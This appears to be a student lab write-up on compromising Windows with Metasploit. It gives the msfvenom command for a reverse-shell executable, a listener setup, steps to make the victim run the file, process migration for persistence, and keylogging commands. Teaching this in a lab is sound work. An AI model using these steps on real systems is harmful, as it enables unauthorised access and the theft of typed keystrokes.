# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-39-15.png>)


Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-42-37.png>)

copy the fun.exe into the apache /var/www/html folder
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-51-00.png>)

Start apache server
sudo systemctl apache2 start
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-51-52.png>)

Check the status of apache2
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-53-22.png>)


Invoke msfconsole:
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-55-37.png>)



Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-19 04-57-51.png>)


Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:
![Alt text](<../Screenshot at 2026-11-24 04-19-24.png>)



On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 10-56-20.png>)


Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 10-58-02.png>)


On kali/parrot give the command exploit
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 10-59-16.png>)


To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 11-00-03.png>)


The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 11-02-41.png>)

at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 11-01-30.png>)


Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 11-03-40.png>)



keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:
![Alt text](<../Screenshot at 2026-11-26 11-04-36.png>)

## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
